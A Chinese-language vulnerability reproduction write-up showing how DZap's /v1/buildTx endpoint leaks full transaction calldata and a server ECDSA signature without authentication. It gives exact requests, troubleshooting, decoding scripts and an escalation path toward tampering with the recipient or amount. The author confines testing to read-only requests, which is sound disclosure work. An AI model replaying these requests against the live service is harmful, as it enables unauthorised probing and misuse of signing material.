# DZap `POST /v1/buildTx` 失败路径零鉴权回显完整上链 calldata（含服务端 ECDSA 签名）

同族实现两条独立路径，先分清主机风格再打：

| 路径 | 主机风格 | 触发条件 | 回执 |
|---|---|---|---|
| A | `zap.<主域>`，参数 `srcChainId/destChainId/estimateGas` | 空余额地址 + `estimateGas:true` → 上游 `EVM error: OutOfFunds` | HTTP **500**，`message` 里整包 viem 错误对象 |
| B | `api.<主域>`，参数 `fromChain/data[]/gasless` | `gasless:false` + allowance 不足 → `-2100 Insufficient token allowance` | HTTP **417**，`error.debuggingData.callData` |

两条都零鉴权（路径 B 的 `x-api-key` 用前端公开值，可从站点 JS 里取）。

---

## 路径 A（实例一 · zap 风格 · 500 直出 viem 请求体）

### 适用面
服务端把 swap 参数 ABI 编码成待签名 calldata（含路由合约、amount/minAmount、recipient/refundee、txnId、65 字节 ECDSA 签名），再调上游 RPC 做 `eth_estimateGas`。上游返错时把**整个 viem 错误对象**原样序列化进响应体。

### 前置条件
- 接口公网可达；零账号 / 零 Cookie / 零 Token / 零 API Key
- `Content-Type: application/json`
- 一个格式合法但**链上无余额**的 EVM 地址（制造 `OutOfFunds`）
- 一组真实存在的 token 对（srcToken / destToken 需能被路由到）
- 必须 `curl --noproxy '*'` 直连（本条是低危信息泄露，代理改写极易误判成「无回显」）

### 0) 参数校验顺序（照此一路补参即可进 500 分支）

```
POST /v1/buildTx  {}   → 400 53B  {"status":"error","message":"srcChainId is required"}
```
按报错逐项补：`srcChainId` → `destChainId` → `srcToken`/`destToken` → `slippage`（0–50，用 1）→ `recipient`（格式合法）→ `account`。

> 补全后 `estimateGas` **不传也会走 estimateGas**（默认开启），不传反而更容易命中回显分支。

### 1) 主判据：500 回显完整 calldata

```
POST /v1/buildTx HTTP/2
Host: zap.<主域>
Content-Type: application/json

{"srcToken":"0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee",
 "destToken":"0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
 "amount":"1000000000000","slippage":1,
 "srcChainId":8453,"destChainId":8453,"estimateGas":true,
 "account":"0x2c80f4a70b41d950726f50672b770ce51824b0e4",
 "recipient":"0x2c80f4a70b41d950726f50672b770ce51824b0e4",
 "refundee":"0x2c80f4a70b41d950726f50672b770ce51824b0e4"}
```
```
HTTP 500  ~15.5–16.3 KB  application/json
{"status":"error","message":"Transaction creation failed.\n\nURL: [redacted-url]\nRequest body: {\"method\":\"eth_estimateGas\",\"params\":[{\"data\":\"0xe10ea0d7...(完整 calldata hex)...\",\"from\":\"0x2c80...\",\"to\":\"0xCE2541ce645A1B232fF2fead53dcD9f369E86bA4\",\"value\":\"0xe8d4a51000\"},\"0x35e40a2\"]}\n \nEstimate Gas Arguments:\n  from: ...\n  to: 0xCE2541...\n  value: 0.000001 ETH\n  data: 0xe10ea0d7...(同一份 calldata 再来一遍)\n\nDetails: EVM error: OutOfFunds\nVersion: viem@2.56.7"}
```

泄露内容（逐项已核实）：
- 路由合约 `to`、`from`、`value`
- 完整 calldata（selector `0xe10ea0d7`，3748 / 3940 字节两种长度，随 txnId 时间戳变化）
  - 首参 32 字节 txnId，前 54 字节可读 ASCII，形如 `<account 前4>-<account 后4>-<unix>`
  - 后续 ABI 编码：deadline（Unix 时间戳）、recipient、minAmount、代币地址、多个动态 bytes 偏移
  - 一处 `0x41`(=65) 长度前缀 + 65 字节 ECDSA 签名
- viem 版本 `2.56.7`、上游 RPC 调用链（URL 被替换成 `[redacted-url]`，但仍回显 method/params）

### 2) 对照：证明是真实待签名交易而非调试噪声

同一请求体把 `estimateGas` 改 `false`：
```
HTTP 200  ~10.4 KB
data.steps[0].data = {"type":"evm","txnId":"0x3263...","callTo":"0xCE2541...","callData":"0xe10ea0d7...(与 500 回显同一条)","value":"1000000000000","estimatedGas":0}
data.path[0].action="swap" / protocol.name="DZap Aggregator"
```
判据：500 回显的 `data` 与 200 成功路径的 `callData` 同源同形。

### 3) 解码辅助

```python
import json
d = json.load(open('bt_500_full.json'))
msg = d['message']
j, end = json.JSONDecoder().raw_decode(msg[msg.find('Request body: ')+14:])   # 后面还跟着 Estimate Gas Arguments 文本
p = j['params'][0]
print(j['method'], {k:(len(v) if k=='data' else v) for k,v in p.items()})
cd = bytes.fromhex(p['data'][2:])
print('calldata bytes', len(cd), 'selector', p['data'][:10])
print('txnId ascii', ''.join(chr(c) if 32<=c<127 else '.' for c in cd[4:52]))
for i in range(0, 12*32, 32): print(i//32, cd[i:i+32].hex())
```
提示：`message` 里 `Request body:` 之后那段 JSON 后面还拼了 `\n \nEstimate Gas Arguments:` 与 `Details:`，直接 `json.loads` 会报 `Extra data` —— 用 `raw_decode` 只吃第一段。

### 4) 判据与常见失败原因
- **命中**：HTTP 500、响应体 >10KB、`message` 含 `Request body:` + `eth_estimateGas` + `Details: EVM error: OutOfFunds` + `Version: viem@`
- **只有 400**：参数没补全，或 `recipient` 格式非法
- **500 但没有 calldata**：`account` 有余额/是合约 → 不触发 `OutOfFunds`；换干净空地址
- **token 对不可路由**：400/500 业务报错，不进入 estimateGas 分支；用该链主流稳定币对
- **响应体积偏小或为空**：走了代理 → 改 `--noproxy '*'`
- 不同次请求 calldata 长度会变（3748 / 3940 字节），因为 txnId 内嵌时间戳；判据看结构不看固定长度

---

## 路径 B（实例二 · api 风格 · gasless:false → 417 直出 debuggingData.callData）

### 适用面
`gasless:false` 走用户自付 gas 分支，服务端仍会构造带 `executeMultiSwapWithWitness` 的完整 calldata。当链上模拟因 allowance 不足失败时，`debuggingData.callData` 把 1924 字节 calldata 原样回吐。

### 前置条件
- 零账号 / 零 Cookie / 零 Token；`x-api-key` 用前端公开值（从站点 JS 取，不是秘密）
- 自建**无余额无授权**地址作 sender / recipient / refundee（确保 allowance 必然失败）
- 一组可路由的 token 对（本例 Base 8453：USDC `0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913` → WETH `0x4200000000000000000000000000000000000006`）
- `curl --noproxy '*'` 直连；串行 ≤2 req/s（实测 `x-ratelimit-limit: 10` / `x-ratelimit-window: 60`）

### 1) 主判据（单发）

```
POST /v1/buildTx HTTP/2
Host: api.<主域>
Content-Type: application/json
x-api-key: <前端公开值>

{"fromChain":8453,"sender":"<空余额地址>","refundee":"<空余额地址>","integratorId":"<聚合器标识>","gasless":false,"private":false,"hasPermit2ApprovalForAllTokens":true,
 "data":[{"srcToken":"0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913","destToken":"0x4200000000000000000000000000000000000006","amount":"1000000","srcDecimals":6,"destDecimals":18,"toChain":8453,"protocol":"uniswap","recipient":"<空余额地址>","slippage":1}]}
```
```
HTTP/2 417
{"status":"error","txId":"0x3078...","code":-2100,"message":"Insufficient token allowance",
 "hint":"Approve a higher allowance and retry.","action":"INCREASE_ALLOWANCE",
 "details":{"revertReason":"ERC20: transfer amount exceeds allowance"},
 "failedPairs":["8453_0x833589...-8453_0x4200..."],
 "debuggingData":{"callData":"0x50d52584...(3850 hex = 1924 字节)"}}
```

### 2) 阴性对照（必做）

同一 body 仅把 `"gasless":false` 改为 `"gasless":true` 重发 →
```
HTTP 200 {"status":"success","txId":"0x3078...","onlySwapData":false,
 "transaction":{"executorFeesHash":"0x97bf...","swapDataHash":"0x4320...","txType":"swap","value":"0"},
 "quotes":{...},"fees":{...}}
```
**无 callData、无签名** ⇒ 泄露仅限 `gasless:false` 的失败回显路径，不是接口常态。

### 3) calldata 结构判据（实例二解码结果）

`selector = 0x50d52584`（`executeMultiSwapWithWitness`）。按 32 字节字长切分后能定位：

| 偏移 | 内容 |
|---|---|
| 0x0000 | 32 字节 txnId，前段可读 ASCII `<addr 前4>-<addr 后4>-<unix ms>` + 0x00 填充 |
| 0x00a0 | sender / srcToken / destToken / amount / minDest |
| ~0x01a0 | 内部执行合约地址（未在其他事实中出现，值得单独记录） |
| ~0x0260 | `0x0041`（=65）长度前缀 + 64B r/s + 1B v 的 **完整 ECDSA 签名** |
| ~0x03e0/0x0400 | approveTo / executor 地址（出现两次） |
| ~0x0460 | `0x07` + ASCII provider 字符串（如 `uniswap`，provider 名上链） |
| ~0x04a0 | 内嵌 uniswap 路由 calldata（含 pool/router 地址） |
| ~0x0580 | unix 时间戳；fee 字（如 0x0000c842=50000） |

判据脚本：

```python
import json
d = json.load(open('bt417.json'))
cd = bytes.fromhex(d['debuggingData']['callData'][2:])
print('bytes', len(cd), 'selector', cd[:4].hex())            # 期望 0x50d52584
print('txnId', ''.join(chr(c) if 32<=c<127 else '.' for c in cd[:48]))
for i in range(0, min(len(cd), 1600), 32):                    # 逐字打印找 0x41 前缀签名段
    print(i//32, cd[i:i+32].hex())
```

### 4) 常见失败原因
- **200 而不是 417**：`gasless` 传了 true；或 sender 已有足够 allowance（必须用无授权地址）
- **400**：`data[]` 缺字段（amount / srcDecimals / destDecimals / toChain / protocol / slippage 都要）；`integratorId` 需为有效值
- **429**：该接口按 IP/XFF 分桶，10 req/60s；退避 60s，别并发
- **响应里 callData 为空**：不同 `protocol` 分支（非 uniswap）构造器可能不同，换回主流路由重试

---

## 影响与升级路径（不夸大）

1. 泄露**路由/执行合约地址 + 完整构造布局 + 服务端签名位置** → 可离线逆向签名域（EIP-712 / 自研 meta-tx），验证「签名是否与 amount/recipient 强绑定」。若绑定不严，才有改 recipient / 改金额的空间。
2. 实例二的签名位于 `transferFrom` 失败点**之后**，而 zap 域阴性对照中未覆盖 verifier 时同类调用会在更早阶段以 `0xca31867a UnauthorizedSigner` 回滚 ⇒ 该签名在本次 calldata 上**已通过签名校验**，属有效签名物料（但不等于可自选消息签名）。
3. `txnId` 内嵌 `txnId = <account 前4>-<account 后4>-<unix 时间戳/毫秒>`，可作为服务端订单号生成规则线索。
4. **未定论项**：签名是否绑定 `_inputTokens.amount` 与 `recipient` —— 基线 amount 翻倍时签名确实不同，但两次请求的 txId 时间戳与 calldata 内 unix 时间戳同时变化，存在时间变量混淆；需用 `eth_call` + stateOverride 做单变量判定。**不要把这条直接外推成"可改收款地址/可盗资金"。**
5. 定级 medium：零鉴权可免费领取内部合约地址、完整 calldata 结构与已过校验的签名物料；尚无可证实的资金损失路径。

## 边界

只发只读构造请求（不广播交易、不带私钥、不使用第三方地址）；未做暴破与 DoS。